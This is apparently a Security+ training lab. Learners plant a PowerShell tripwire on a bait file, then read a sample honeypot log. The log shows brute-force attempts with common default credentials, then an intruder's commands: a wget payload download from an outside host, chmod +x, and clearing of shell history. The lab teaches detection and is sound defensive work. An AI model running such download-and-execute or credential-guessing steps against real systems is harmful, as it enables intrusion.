# Lab 22: Set a tripwire and read a honeypot

[Read the notes](../22-hardening-and-honeypots.md) | [Watch the video](https://youtu.be/MnDwNrD-hhw) | [All labs](README.md)

**What you'll do:** Plant a tripwire file on your own computer, set it off and read what an attacker did inside a honeypot.

**Exam objective:** 4.1

**Time:** 20 minutes

**Before you start:** Do the [five minute setup](README.md#set-up-once) once, then open PowerShell and run `cd $HOME\secplus-labs`. Works without admin rights. The tripwire watches one folder that you make for this lab.

### 1. Make the bait

```powershell
New-Item -ItemType Directory lab22 | Out-Null
cd lab22
New-Item -ItemType Directory bait | Out-Null
"Nothing useful in here." | Set-Content bait\passwords-2027.txt
```

A file with a name like that is hard for a thief to ignore. You know that nobody has a good reason to touch it.

### 2. Set the tripwire

Paste the whole block at once.

```powershell
$log = Join-Path (Get-Location).Path "alerts.txt"
$watcher = New-Object IO.FileSystemWatcher (Join-Path (Get-Location).Path "bait")
$action = { "ALERT $($Event.SourceEventArgs.ChangeType) $($Event.SourceEventArgs.Name)" | Add-Content $Event.MessageData }
foreach ($kind in "Changed", "Renamed", "Deleted") {
  Register-ObjectEvent $watcher $kind -SourceIdentifier "trip-$kind" -MessageData $log -Action $action | Out-Null
}
$watcher.EnableRaisingEvents = $true
```

### 3. Set it off

```powershell
Rename-Item bait\passwords-2027.txt taken.txt
Start-Sleep 1
Remove-Item bait\taken.txt
Start-Sleep 1
Get-Content alerts.txt
```

You should see:

```text
ALERT Renamed taken.txt
ALERT Deleted taken.txt
```

You might see an extra line or two. Windows sometimes reports one action twice.

This tripwire sees a file being changed, renamed or deleted. It **doesn't** see someone only opening it. Tools made for honeyfiles do.

### 4. Take the tripwire down

```powershell
"Changed", "Renamed", "Deleted" | ForEach-Object { Unregister-Event "trip-$_" }
$watcher.Dispose()
cd ..
```

### 5. Read a honeypot's log

This fake server let someone in on purpose. The addresses belong to nobody.

```powershell
$pot = Import-Csv .\files\22-honeypot-log.csv
$pot | Format-Table -Wrap
```

You should see:

```text
time                source_ip     event         detail
----                ---------     -----         ------
2027-01-16 02:00:00 203.0.113.88  login_failed  root / 123456
2027-01-16 02:00:04 203.0.113.88  login_failed  admin / admin
2027-01-16 02:00:08 203.0.113.88  login_failed  root / password
2027-01-16 02:00:12 203.0.113.88  login_failed  pi / raspberry
2027-01-16 02:00:16 203.0.113.88  login_failed  admin / 1234
2027-01-16 02:00:20 203.0.113.88  login_failed  user / user
2027-01-16 02:00:24 203.0.113.88  login_failed  root / root
2027-01-16 02:00:30 203.0.113.88  login_success root / admin123
2027-01-16 02:00:36 203.0.113.88  command       uname -a
2027-01-16 02:00:41 203.0.113.88  command       cat /proc/cpuinfo
2027-01-16 02:00:46 203.0.113.88  command       wget http://198.51.100.99/x.sh
2027-01-16 02:00:51 203.0.113.88  command       chmod +x x.sh
2027-01-16 02:00:56 203.0.113.88  command       history -c
2027-01-16 03:00:00 198.51.100.14 login_failed  admin / admin
2027-01-16 03:00:09 198.51.100.14 login_failed  ubnt / ubnt
```

New to Linux? `cat /proc/cpuinfo` shows the processor, `wget` downloads a file, `chmod +x` makes it runnable and `history -c` clears the list of past commands.

### 6. Answer three questions

- How many seconds passed between the first guess and getting in?
- Was that a person or a program?
- What did they want the server for?

<details><summary>Answers</summary>

- **30 seconds.** Seven guesses failed and the eighth worked.
- **A program.** It guessed every four seconds from a list of common passwords.
- **To run their own software.** They checked how strong the processor was, downloaded a file, made it runnable and cleared the history to hide it.

Now you know an address to block and a file to look for on your real servers.

</details>

## On the exam

Normal work never touches bait, so its alerts are rarely false. A **honeyfile** is a fake file, a **honeypot** is a fake system, a **honeynet** is several of them and a **honeytoken** is a fake key or record.

## Undo it

Step 4 stops the tripwire. Then run `cd $HOME\secplus-labs` and `Remove-Item lab22 -Recurse`.

## Credit

The ideas of a tripwire file and reading honeypot logs came from the [deception and honeypots lessons](https://github.com/ChiefGyk3D/Clouds-Against-Humanity/wiki/Deception-and-Honeypots-Start-Here) in Clouds Against Humanity (Apache-2.0). The steps, the log and the questions here are ours.

---

Next: [Lab 23: Fix the firewall rules](23-fix-the-firewall-rules.md)
